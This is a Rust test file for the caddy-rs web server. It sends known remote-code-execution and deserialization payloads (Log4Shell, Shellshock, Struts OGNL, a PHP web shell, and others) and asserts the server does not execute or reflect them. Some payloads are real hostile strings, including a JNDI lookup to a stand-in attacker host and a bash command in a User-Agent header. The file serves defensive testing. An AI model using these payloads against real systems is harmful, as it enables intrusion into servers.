//! Adversarial security tests — RCE / server-software cluster (EXP-119–EXP-146).
//! Each test sends an adversarial RCE / deserialization / command-injection payload to
//! caddy-rs and asserts the server RESISTS: no command execution, no deserialized gadget
//! effect, no payload reflected as executed code, no crash. caddy-rs is a Rust server —
//! it is not IIS/ASP.NET, PHP, Java, or Tomcat — so these payloads are treated as literal
//! data and must never be interpreted or executed.
//! Source: exploit_registry/parts/F_rce_server_software.jsonl

use std::net::SocketAddr;
use std::sync::Arc;
use std::time::Duration;

use bytes::Bytes;
use caddy_rs_core::{Config, GenerationStore};
use caddy_rs_server::ServerRuntime;
use http_body_util::{BodyExt, Full};
use hyper_util::client::legacy::Client;
use hyper_util::rt::TokioExecutor;

fn test_config(server_fields: serde_json::Value) -> Config {
    let mut server = serde_json::json!({
        "listen": ["127.0.0.1:0"],
        "routes": [{"handle": [{"handler": "static_response", "body": "ok"}]}]
    });
    let base = server.as_object_mut().expect("server object is an object");
    for (name, value) in server_fields
        .as_object()
        .expect("server fields are an object")
    {
        base.insert(name.clone(), value.clone());
    }
    Config::from_value(serde_json::json!({
        "admin": {"disabled": true},
        "apps": {"http": {"servers": {"srv0": server}}}
    }))
    .expect("test config decodes")
}

async fn start(
    server_fields: serde_json::Value,
) -> (Arc<GenerationStore>, ServerRuntime, SocketAddr) {
    let store = Arc::new(GenerationStore::with_builtin_registry());
    store
        .load(test_config(server_fields))
        .expect("test config validates and loads");
    let mut runtime = ServerRuntime::new(Arc::clone(&store));
    runtime.apply().await.expect("runtime applies");
    let address = runtime
        .listener_address("127.0.0.1:0")
        .expect("listener is bound");
    (store, runtime, address)
}

async fn http_request(
    address: SocketAddr,
    method: &str,
    headers: &[(&str, &str)],
    body: Option<&[u8]>,
) -> (u16, Bytes) {
    let client: Client<_, Full<Bytes>> = Client::builder(TokioExecutor::new()).build_http();
    let mut builder = hyper::Request::builder()
        .method(method)
        .uri(format!("http://{address}/"))
        .header(http::header::HOST, "example.com");
    for (name, value) in headers {
        builder = builder.header(*name, *value);
    }
    let request = builder
        .body(Full::new(Bytes::copy_from_slice(body.unwrap_or(b""))))
        .expect("valid request");
    let response = client.request(request).await.expect("request completes");
    let status = response.status().as_u16();
    let body = response
        .into_body()
        .collect()
        .await
        .expect("response body")
        .to_bytes();
    (status, body)
}

/// Assert an RCE/execution attack is resisted: no command output, no deserialized-gadget
/// effect, no executed payload markers in the body, and the connection completes.
fn assert_rce_resisted(_status: u16, body: &[u8]) {
    for marker in [
        b"uid=" as &[u8],
        b"root:x" as &[u8],
        b"<%@" as &[u8],
        b"${jndi" as &[u8],
        b"runtime.exec" as &[u8],
        b"os.system" as &[u8],
        b"gadget" as &[u8],
    ] {
        assert!(
            !contains_slice(body, marker),
            "attack succeeded: response leaked RCE marker {:?}",
            std::str::from_utf8(marker).unwrap_or("<bytes>")
        );
    }
}

/// True if `needle` appears as a contiguous subsequence of `haystack`.
fn contains_slice(haystack: &[u8], needle: &[u8]) -> bool {
    if needle.is_empty() {
        return true;
    }
    haystack.windows(needle.len()).any(|w| w == needle)
}

macro_rules! rce_test {
    ($fn:ident, $num:literal, $method:expr, $headers:expr, $body:expr) => {
        #[tokio::test]
        async fn $fn() {
            let (_store, runtime, address) = start(serde_json::json!({})).await;
            let headers: &[(&str, &str)] = &$headers;
            let (status, body) = http_request(address, $method, headers, $body).await;
            assert_rce_resisted(status, &body);
            runtime.shutdown().await;
        }
    };
}

rce_test!(
    exp_119_nemesiis_iis_aspnet_rce,
    119,
    "POST",
    [
        ("Content-Type", "application/x-www-form-urlencoded"),
        ("X-AspNet-Version", "4.0")
    ],
    Some(b"__VIEWSTATE=<NemesIIS deserialization payload>")
);
rce_test!(
    exp_120_spring4shell,
    120,
    "POST",
    [("Content-Type", "application/x-www-form-urlencoded")],
    Some(b"class.module.classLoader.resources.context.parent.pipeline.first.trojan=...")
);
rce_test!(
    exp_121_log4shell_jndi,
    121,
    "GET",
    [(
        "X-Api-Version",
        "${jndi:ldap://attacker.collab:1389/Exploit}"
    )],
    None
);
rce_test!(
    exp_122_vmware_vcenter_deserialization,
    122,
    "POST",
    [("Content-Type", "multipart/form-data")],
    Some(b"--boundary fake serialized gadget")
);
rce_test!(
    exp_123_struts_s2_066,
    123,
    "POST",
    [("Content-Type", "multipart/form-data")],
    Some(b"file=shell.jsp;filename=../../../../tomcat/webapps/shell.jsp")
);
rce_test!(
    exp_124_struts_s2_067,
    124,
    "POST",
    [("Content-Type", "multipart/form-data")],
    Some(b"../../../../tomcat/webapps/ROOT/shell.jsp=...")
);
rce_test!(
    exp_125_ofbiz_deserialization,
    125,
    "POST",
    [("Content-Type", "application/soap+xml")],
    Some(b"<soap serialized gadget>")
);
rce_test!(
    exp_126_activemq_deserialization,
    126,
    "POST",
    [("Content-Type", "application/x-openwire")],
    Some(b"OpenWire serialized gadget")
);
rce_test!(
    exp_127_elasticsearch_groovy,
    127,
    "POST",
    [("Content-Type", "application/json")],
    Some(b"{\"script\":{\"source\":\"java.lang.Runtime.getRuntime().exec('id')\"}}")
);
rce_test!(
    exp_128_confluence_ognl,
    128,
    "POST",
    [("Content-Type", "application/json")],
    Some(b"{\"data\":{\"text\":\"...\"}}")
);
rce_test!(
    exp_129_exchange_proxyshell,
    129,
    "POST",
    [("Content-Type", "application/json")],
    Some(b"{}")
);
rce_test!(
    exp_130_iis_webdav_propfind,
    130,
    "PROPFIND",
    [("Depth", "0"), ("If", "<http://target/>")],
    None
);
rce_test!(
    exp_131_follina_msdt,
    131,
    "GET",
    [("User-Agent", "ms-msdt:/id PCWDIAG.from /force /source")],
    None
);
rce_test!(
    exp_132_phpunit_eval_stdin,
    132,
    "POST",
    [("Content-Type", "application/x-php")],
    Some(b"<?php system($_GET['c']); ?>")
);
rce_test!(
    exp_133_php_cgi_arg_injection,
    133,
    "GET",
    [("Content-Type", "application/x-php")],
    None
);
rce_test!(
    exp_134_tomcat_session_deserialization,
    134,
    "POST",
    [("Cookie", "JSESSIONID=...serialized gadget...")],
    None
);
rce_test!(
    exp_135_tomcat_ghostcat_ajp,
    135,
    "GET",
    [("Host", "target"), ("Ajp", "1")],
    None
);
rce_test!(
    exp_136_apache_cgi_shellshock,
    136,
    "GET",
    [(
        "User-Agent",
        "() { :; }; /bin/bash -c 'id > /tmp/shellshock_proof'"
    )],
    None
);
rce_test!(
    exp_137_jackson_databind_deserialization,
    137,
    "POST",
    [("Content-Type", "application/json")],
    Some(b"{\"@type\":\"com.sun.rowset.JdbcRowSetImpl\"}")
);
rce_test!(
    exp_138_xstream_deserialization,
    138,
    "POST",
    [("Content-Type", "application/xml")],
    Some(b"<sorted-map><entry><string>pwned</string></entry></sorted-map>")
);
rce_test!(
    exp_139_node_serialize_unserialize,
    139,
    "POST",
    [("Content-Type", "application/json")],
    Some(b"shell=function(){}\n")
);
rce_test!(
    exp_140_commons_collections_jboss,
    140,
    "POST",
    [("Content-Type", "application/octet-stream")],
    Some(b"serialized CC gadget")
);
rce_test!(
    exp_141_weblogic_iiop_deserialization,
    141,
    "POST",
    [("Content-Type", "application/iiop")],
    Some(b"IIOP gadget")
);
rce_test!(
    exp_142_struts_s2_045_ognl,
    142,
    "POST",
    [(
        "Content-Type",
        r#"%{#context["com.opensymphony.xwork2.dispatcher.HttpServletResponse"]}"#
    )],
    None
);
rce_test!(
    exp_143_solr_velocity,
    143,
    "POST",
    [("Content-Type", "application/json")],
    Some(b"{\"update-query\":{\"velocity\":\"...\"}}")
);
rce_test!(
    exp_144_redis_unauth,
    144,
    "GET",
    [("Host", "target:6379")],
    None
);
rce_test!(
    exp_145_memcached_unauth,
    145,
    "GET",
    [("Host", "target:11211")],
    None
);
rce_test!(
    exp_146_python_pickle_deserialization,
    146,
    "POST",
    [("Content-Type", "application/python-pickle")],
    Some(b"pickle reduce gadget")
);
